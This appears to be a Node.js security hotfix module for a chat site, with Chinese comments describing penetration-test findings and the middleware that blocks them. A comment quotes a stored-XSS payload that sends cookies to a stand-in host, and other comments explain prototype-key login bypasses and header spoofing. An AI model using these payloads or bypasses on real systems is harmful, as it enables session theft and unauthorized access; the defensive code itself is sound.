'use strict';
// ============ 橘域网安全热修模块 (2026-12-20 渗透测试产出) ============
// 目标: 尽量不改原有文件, 一个 require + 若干中间件堵住 P0/P1。
// 用法见同目录 README.md / apply.sh

const path = require('path');
const crypto = require('crypto');

// ---- 0) [2026-12-29 P0 根因修复] 用户可控键的字典一律用空原型 ----
// 根因: 全站 42 个文件都用 `tokens[req.headers.authorization]` 做鉴权闸门,
//       而 {} 继承 Object.prototype, 于是 Authorization: constructor / toString /
//       valueOf 这类「原型链键」取到的是一个函数/对象(真值), 不是 undefined。
//       结果: 不带任何凭证就能过 `if (!username) return 401`。
//       生产实测(2026-12-29): /api/search 返 200+真实结果, /api/history 越过 401,
//       /api/upload 可落盘, /api/links 可写可删, /api/forgot-password 能往频道灌消息。
// 做法: 凡是「键来自请求/文件」的映射表(users/tokens/tokenTimes/histories/
//       channelMeta/pinnedMessages/balances/inventory/recipes/lists/冷却表…)
//       全部 Object.create(null)。这样 obj[prototypeKey] 恒为 undefined,
//       所有既有的 `if (!tokens[x])` 判空自动重新成立——一处修完全站生效,
//       无需逐个改 42 个文件的调用点(逐个改更容易漏)。
function nullDict(src) {
  const o = Object.create(null);
  if (src && typeof src === 'object') {
    for (const k of Object.keys(src)) o[k] = src[k];
  }
  return o;
}

// ---- 0b) 消息附件 url 白名单 (P1) ----
// 根因: socket 的 image/file/audio_message 把客户端传的 url 原样入库并广播,
//       前端只做 escapeAttr(不拦 javascript:), 而 CSP 的 script-src 带 'unsafe-inline',
//       于是 <a href="javascript:…"> 一点即同源任意 JS。
//       真实历史数据里附件 url 只有 /uploads/ 与 /stickers/ 两种前缀, 白名单不误伤。
const MSG_URL_PREFIX = /^\/(uploads|avatars|stickers|system-stickers|list-icons|images|icons|night-outputs)\//;
function msgUrlSafe(u) {
  if (u === undefined || u === null || u === '') return null;
  const s = String(u);
  if (s.length > 240 || s.indexOf('..') !== -1 || s.indexOf('\u0000') !== -1) return null;
  if (!MSG_URL_PREFIX.test(s)) return null;
  return /^\/[A-Za-z0-9!$&'()*+,\-.:_~%@\/]+$/.test(s) ? s : null;
}

// ---- 0c) 经纬度/短文本净化 (P1) ----
// 根因: location_message 服务端不做 Number 转换, 前端把 m.lng 裸拼进 href 属性
//       ("...position=' + m.lng + ',' + m.lat"), 属性注入直接可行。
function coord(v, lo, hi) {
  const n = Number(v);
  if (!Number.isFinite(n) || n < lo || n > hi) return null;
  return Math.round(n * 1e6) / 1e6;
}
function text(v, max) {
  if (v === undefined || v === null) return null;
  // ⚠ 保留 \t 与 \n: 聊天输入框支持 Shift+Enter 多行, 全量剥控制字符会把
  //   用户的多行消息压成一行(自我回归)。只剥除会破坏日志/HTML/解析的其余控制符。
  return String(v)
    .replace(/[\u0000-\u0008\u000b\u000c\u000e-\u001f\x7f]/g, '')
    .replace(/\r\n?/g, '\n')
    .slice(0, max);
}

// ---- 0d) 常量时间比较 (P2) ----
// 口令/API key 的 === 会因短路可计时, 改成等长才比 + timingSafeEqual。
function safeEqual(a, b) {
  if (typeof a !== 'string' || typeof b !== 'string') return false;
  const ba = Buffer.from(a), bb = Buffer.from(b);
  if (ba.length !== bb.length) return false;
  return crypto.timingSafeEqual(ba, bb);
}

// ---- 0f) [2026-12-29] 深一层空原型化 ----
// nullDict 只保护最外层。但真正被用户键索引的往往是内层映射，例如
//   foodData.inventory[user.id]        —— 内层是 JSON.parse 出来的普通对象
//   foodData.recipes[user.id] / listData.lists[id] / balances[uid]
// 实测: POST /api/food/sell {emoji:'constructor'} 时
//   inv['constructor'] 取到 Object 构造函数(真值) → 绕过 `if (!inv[emoji])` 库存校验,
//   且 prices['constructor'] 返回函数 → total = 函数 * count = NaN →
//   addBoundOrange(uid, NaN) 把 bal.bound/oranges 永久写成 NaN(钱包作废)。
// deepNull 把纯对象的原型摘掉(数组保持数组、元素递归)，一次覆盖全站加载点。
function deepNull(v, depth) {
  if (depth === undefined) depth = 0;
  if (Array.isArray(v)) {
    if (depth > 8) return v;
    for (let i = 0; i < v.length; i++) v[i] = deepNull(v[i], depth + 1);
    return v;
  }
  if (v && typeof v === 'object' && depth <= 8) {
    const o = Object.create(null);
    for (const k of Object.keys(v)) o[k] = deepNull(v[k], depth + 1);
    return o;
  }
  return v;
}

// ---- 0e) [2026-12-29] 请求体/参数原型键护栏 ----
// 场景: 大量路由把 req.body 里的字段当字典键直接写, 例如 market/snacks 的
//   inv[emoji] = (inv[emoji] || 0) + 1。若 emoji = '__proto__' 且值是对象,
//   赋值会触发 Object.prototype.__proto__ setter, 把该对象的原型换掉,
//   于是 inv['🦞'] 这类"本不存在的键"突然读到继承值 —— 可凭空造库存/绕判空。
//   (全站没有 Object.assign(target, req.body) 这类写法, 因此不构成全局污染,
//    但每个 router 各自补判空不现实, 这里在入口一次性拦掉三个危险键名。)
const POISON_KEYS = new Set(['__proto__', 'constructor', 'prototype']);
function findPoisonKey(obj, depth) {
  if (!obj || typeof obj !== 'object') return null;
  if (depth > 6) return 'depth';
  for (const k of Object.keys(obj)) {
    if (POISON_KEYS.has(k)) return k;
    if (obj[k] && typeof obj[k] === 'object') {
      const inner = findPoisonKey(obj[k], depth + 1);
      if (inner) return inner;
    }
  }
  return null;
}
function guardBodyKeys(app) {
  const check = (req, res, next) => {
    const hit = findPoisonKey(req.body, 0) || findPoisonKey(req.query, 0) || findPoisonKey(req.params, 0);
    if (hit) {
      console.warn('[安全] 拦截含 ' + hit + ' 键的请求:', req.method, req.path, clientIpTrusted(req));
      return res.status(400).json({ ok: false, msg: '参数包含非法字段名' });
    }
    next();
  };
  // 只护 API, 不碰静态资源; 必须在 express.json 之后、任何业务路由之前挂
  app.use((req, res, next) => {
    if (req.path.indexOf('/api/') !== 0) return next();
    return check(req, res, next);
  });
}

/**
 * [2026-12-31] 会改磁盘状态的 GET 路由的同源门禁。
 *
 * 背景: cookie 的 SameSite 从 Strict 改成 Lax 是为了修“跨站跳转/书签进入时不带 cookie
 * 导致刷新后丢登录态”。Lax 允许顶层导航(含跨站)携带 cookie, 于是“GET 却写盘”的接口
 * 就多了被跨站导航触发的可能。
 *
 * 实现: 只看 Sec-Fetch-Site。它由浏览器自动加入、页面 JS 无法伪造。
 * ❗故意 fail-open: 头缺失时放行。该站用户分布在手机/平板/老版本内核上,
 * 老浏览器不发这个头; 若 fail-close 会把真用户拒登(拿安全换可用性)。
 * 而 CSRF 本来就必须发生在“会发该头的现代浏览器”里, 所以只驳 cross-site
 * 已经封住实际攻击面。
 */
function sameOriginWrite(paths) {
  const set = new Set(paths);
  return (req, res, next) => {
    const site = String(req.headers['sec-fetch-site'] || '').toLowerCase();
    if (site === 'cross-site') {
      console.warn('[安全] 拦截跨站触发的写型 GET:', req.path, clientIpTrusted(req));
      return res.status(403).json({ ok: false, msg: '请从站内打开该功能' });
    }
    next();
  };
}

function stateChangingGetGuard(app, paths) {
  const mw = sameOriginWrite(paths);
  const set = new Set(paths);
  app.use((req, res, next) => {
    if (req.method !== 'GET') return next();
    if (!set.has(req.path)) return next();
    return mw(req, res, next);
  });
}

// ---- 1) 反代信任修正: 只有 nginx(127.0.0.1) 追加的 XFF 最后一跳可信 ----
// 原实现取 XFF 第一个值 => 攻击者自填假 IP, 登录限速形同虚设(实测 8 连错全部 200)。
function clientIpTrusted(req) {
  const sock = req.socket.remoteAddress || '';
  const isLocalProxy = sock === '127.0.0.1' || sock === '::1' || sock === '::ffff:127.0.0.1';
  if (!isLocalProxy || !proxyTrusted(req)) return sock; // 非可信代理: 只认 socket, 忽略一切伪造头
  // 经本机 nginx: X-Real-IP 由 nginx 强制覆写(proxy_set_header X-Real-IP $remote_addr),
  // 客户端无法透过 nginx 伪造它; 直连 3000 时若攻击者自带该头, 仍会被 socket 层兜住。
  const xr = req.headers['x-real-ip'];
  if (xr) {
    const v = String(xr).split(',')[0].trim();
    if (/^[0-9a-fA-F:.]+$/.test(v)) return v;
  }
  const xf = req.headers['x-forwarded-for'];
  if (xf) {
    const hops = String(xf).split(',').map(s => s.trim()).filter(Boolean);
    return hops[hops.length - 1] || sock;
  }
  return sock;
}

// ---- 1b) 代理来源验证（共享密钥）----
// 根本问题: node 收到源地址=127.0.0.1 的请求时, 无法区分它是
//   a) nginx 反代(头部可信) 还是 b) 任意本机进程/直连 3000 的攻击者
//      (头部可伪造)。https-proxy(xfwd:true) 只追加 XFF 不覆写
//   X-Real-IP, 客户端自填的 X-Real-IP 会原样透传, 就属于这种情况。
// 方案: nginx 加一行 proxy_set_header X-Proxy-Secret <密钥>, node 的
//   .env 配同一个 INVITE/限流才信任代理头; 无密钥则只认 socket。
//   未配置密钥时行为退回"信任回环头"(兼容现有部署), 推荐上线时配齐。
function proxyTrusted(req) {
  const secret = process.env.PROXY_SHARED_SECRET || '';
  if (!secret) return true; // 未启用: 维持旧语义(本机 nginx 可信)
  return String(req.headers['x-proxy-secret'] || '') === secret;
}

// ---- 1c) 启动时删除不可信来源的 X-Real-IP ----
// 仅在启用共享密钥时生效: 无密钥头的请求(直连/经 https-proxy)
// 携带的 X-Real-IP 一律作废, 回退 socket 地址。
// 必须在路由取 IP 之前执行, 故在 server.js 中紧跟 SEC 引入后 app.use。
function sanitizeUpstreamHeaders(app) {
  if (!process.env.PROXY_SHARED_SECRET) return; // 未启用则不动作(避免误删 nginx 合法头!)
  app.use((req, res, next) => {
    if (!proxyTrusted(req)) delete req.headers['x-real-ip'];
    next();
  });
}

// ---- 2) Tailscale 免密登录彻底封死 (本次 P0 根因) ----
// 根因: server.js 直接信任客户端头 Tailscale-User-Login, 而"必须来自 127.0.0.1"
//       的安全锁在 nginx 反代后恒为真 => 任何人一个 curl 即拿到超管 token。
// 策略: 默认直接 404。仅在显式开启 ENABLE_TS_LOGIN=1 且请求确实来自
//       Tailscale 网段(100.64.0.0/10)且没有经过任何 HTTP 代理时放行。
const TS_NET = /^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./;
function blockTailscaleLogin(app) {
  const enabled = process.env.ENABLE_TS_LOGIN === '1';
  const hook = (req, res, next) => {
    if (req.path !== '/api/tailscale-login') return next();
    if (!enabled) return res.status(404).json({ ok: false, msg: 'not found' });
    const real = clientIpTrusted(req);
    if (!TS_NET.test(real)) {
      console.warn('[安全] 拦截非 Tailscale 来源的免密登录尝试:', real);
      return res.status(403).json({ ok: false, msg: '拒绝非受信任来源' });
    }
    // 经过 nginx(HTTP 反代)时 Tailscale 身份头可被伪造, 一律不放行
    if (req.headers.via || req.headers['x-forwarded-proto'] || req.headers['x-real-ip']) {
      return res.status(403).json({ ok: false, msg: '反代链路下禁用免密登录' });
    }
    next();
  };
  app.use(hook);
  // 顺手把上游那个"永远为真"的自检也变成硬闸: 兜住路由内部逻辑顺序差异
  app.use((req, res, next) => {
    if (req.path === '/api/tailscale-login' && !enabled) req.tailscaleLogin = undefined;
    next();
  });
}

// ---- 3) 表情回应白名单 (P0 存储型 XSS) ----
// 根因: socket.on('toggle_reaction') 对 emoji 零校验, 原样存进 data.json 并广播;
//       前端 index.html 用 '<span onclick="toggleReaction(this, \'' + e + '\')"
//       裸拼 => 频道内所有人被触发任意 JS。实测 payload:
//       ');fetch('//evil.example/x?c='+document.cookie);//
// 这里在 socket 层之前把非法 emoji 直接丢包(对已连客户端生效需配合重启)。
function reactionKeySafe(e) {
  const s = String(e == null ? '' : e);
  if (!s || Array.from(s).length > 12) return null;                 // 长度兜底
  if (/[<>"'`\\\/|&$;=(){}\[\]+*?:!]/.test(s)) return null;         // 禁一切可拼进 HTML/JS 的字符
  if (/[\u0000-\u0020\u007f]/.test(s)) return null;                 // 控制字符
  return s;
}

// ---- 3b) CSP 组装 (2026-12-30 加元旦晚会汇聚源) ----
// 联欢晚会的 WHIP/WHEP 是向 mac 那台汇聚机发 fetch(POST SDP)，
// 而 connect-src 'self' 会把它拦死→ 表现为"点了上台没反应"。
// 因此只有 /gala.html 这一个页面、且配置了 GALA_STREAM_BASE 时，
// 才把那一个 origin 追加进 connect-src；其它页面的 CSP 与改动前逐字相同。
// 说明：WebRTC 的媒体面（ICE/STUN/DTLS/SRTP）不走 fetch，不受 CSP 约束，
// 需要放行的只是取/推 SDP 的那两次 HTTP 请求，故只动 connect-src。
let RELAY_ORIGIN_CACHE = { raw: null, origin: '' };
function relayOrigin() {
  const raw = String(process.env.GALA_STREAM_BASE || '').trim();
  if (RELAY_ORIGIN_CACHE.raw === raw) return RELAY_ORIGIN_CACHE.origin;
  let origin = '';
  try {
    const u = new URL(raw);
    // 只接受 http/https 且不含路径/凭据的干净 origin，防止把整段字符串灌进 CSP
    if ((u.protocol === 'https:' || u.protocol === 'http:') && u.hostname &&
        !u.pathname.replace(/\/$/, '') && !u.username && !u.search) {
      origin = u.protocol + '//' + u.host;
    }
  } catch (e) { origin = ''; }
  RELAY_ORIGIN_CACHE = { raw: raw, origin: origin };
  return origin;
}

function cspFor(req) {
  // script-src 里的 cdn.jsdelivr.net 是必需的: dashboard.html 从它加载 echarts.min.js
  let csp =
    "default-src 'self'; img-src 'self' data: blob:; media-src 'self' blob:; " +
    "script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net; style-src 'self' 'unsafe-inline'; " +
    "connect-src 'self' ws: wss:; object-src 'none'; frame-ancestors 'none'; base-uri 'self'";
  const p = (req && req.path) || '';
  if (p === '/gala.html' || p === '/gala') {
    const o = relayOrigin();
    if (o) csp = csp.replace("connect-src 'self' ws: wss:", "connect-src 'self' ws: wss: " + o);
  }
  return csp;
}

// ---- 4) 静态资源安全响应头 + 上传目录去可执行化 (P1) ----
// 根因: 注册用户可上传 evil.html, 经 /uploads/ 同源返回 Content-Type: text/html
//       => 同源任意 JS, HttpOnly cookie 照样被同域脚本窃取。
function hardenStatic(app, UPLOAD_DIR) {
  app.use((req, res, next) => {
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('Referrer-Policy', 'no-referrer');
    if (!res.getHeader('Content-Security-Policy')) {
      res.setHeader('Content-Security-Policy', cspFor(req));
    }
    if (req.path.startsWith('/api/')) res.setHeader('X-Robots-Tag', 'noindex');
    next();
  });
  // uploads 强制下载 + sandbox, 必须在 express.static(public) 之前挂
  if (UPLOAD_DIR) {
    app.use('/uploads', expressLikeNoExec(UPLOAD_DIR));
  }
  app.disable('x-powered-by');
}

function expressLikeNoExec(dir) {
  const express = require('express');
  const mw = express.static(dir, { maxAge: '30d', etag: true });
  return (req, res, next) => {
    // 上传目录只允许图片/音视频/PDF/文档以附件形式下载, 绝不内联渲染
    res.setHeader('Content-Disposition', 'attachment');
    res.setHeader('Content-Security-Policy', "default-src 'none'; sandbox");
    const ext = path.extname(req.path).toLowerCase();
    const NEVER_INLINE = ['.html', '.htm', '.svg', '.xhtml', '.js', '.mjs', '.css', '.xml', '.swf'];
    if (NEVER_INLINE.includes(ext)) return res.status(403).json({ ok: false, msg: '该类型文件禁止直接访问' });
    mw(req, res, next);
  };
}

// ---- 5) /api/links 需要登录 (P1 未鉴权写/删 -> 同学被钓鱼) ----
// 实测: 不带任何凭证即可 POST 添加链接、DELETE 删除任意链接。
function gateLinks(app, tokens) {
  app.use('/api/links', (req, res, next) => {
    if (req.method === 'GET') return next();
    const tk = req.headers.authorization || req.query.token;
    if (!tokens[tk]) return res.status(401).json({ ok: false, msg: '未登录' });
    next();
  });
}

// ---- 6) 管理页服务端门禁 (P2: admin.html 此前无任何服务端校验, 直接 200) ----
function gateAdminPages(app, SUPER_PAGES, tokens, state) {
  const pages = new Set(SUPER_PAGES.concat(['/admin.html', '/links-admin.html']));
  app.use((req, res, next) => {
    if (req.method !== 'GET') return next();
    if (!pages.has(req.path)) return next();
    const tk = req.query.token || (req.cookies && req.cookies['oc_token']);
    const uname = tk && tokens[tk];
    const u = uname && state.users[uname];
    if (!u || !u.isSuperAdmin) return res.status(403).send('Forbidden: 仅超级管理员可访问');
    next();
  });
}

// ---- 7) 启动横幅不再打印管理员口令 ----
function silenceSecretPrint() {
  const orig = console.log;
  console.log = function (...args) {
    const line = args.map(a => (typeof a === 'string' ? a : '')).join(' ');
    if (/管理员口令|超级管理员口令/.test(line)) return; // pm2 logs / journalctl 会永久留存
    return orig.apply(console, args);
  };
}

// ---- 8) SSRF 补刀: 主机名也要解析后判 IP ----
// 原 assertSafeUrl 只拦"字面量内网 IP", 未拦 evil.com -> A 记录指向
// 100.100.100.200(阿里云元数据)/127.0.0.1, DNS 重绑同样可绕。
const dns = require('dns').promises;
async function assertSafeUrlAsync(raw) {
  let u;
  try { u = new URL(String(raw)); } catch { return 'URL 格式错误'; }
  if (!['http:', 'https:'].includes(u.protocol)) return '仅支持 http/https';
  const h = u.hostname.toLowerCase().replace(/^\[|\]$/g, '');
  const badIp = (ip) =>
    /^(127\.|10\.|192\.168\.|169\.254\.|0\.)/.test(ip) ||
    /^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./.test(ip) ||
    /^172\.(1[6-9]|2\d|3[01])\./.test(ip) ||
    ip === '::1' || /^(fc|fd|fe80)/i.test(ip);
  if (/^\d+\.\d+\.\d+\.\d+$/.test(h)) return badIp(h) ? '禁止访问内网地址' : null;
  if (/^[a-f0-9:]+$/.test(h) && h.includes(':')) return badIp(h) ? '禁止访问内网地址' : null;
  try {
    const recs = await dns.lookup(h, { all: true, verbatim: true });
    if (!recs.length) return '域名无法解析';
    for (const r of recs) if (badIp(r.address)) return '禁止解析到内网/元数据地址';
  } catch (e) { return '域名解析失败'; }
  return null;
}

module.exports = {
  cspFor,
  relayOrigin,
  nullDict,
  deepNull,
  guardBodyKeys,
  sameOriginWrite,
  stateChangingGetGuard,
  findPoisonKey,
  msgUrlSafe,
  coord,
  text,
  safeEqual,
  clientIpTrusted,
  proxyTrusted,
  sanitizeUpstreamHeaders,
  blockTailscaleLogin,
  reactionKeySafe,
  hardenStatic,
  gateLinks,
  gateAdminPages,
  silenceSecretPrint,
  assertSafeUrlAsync,
};
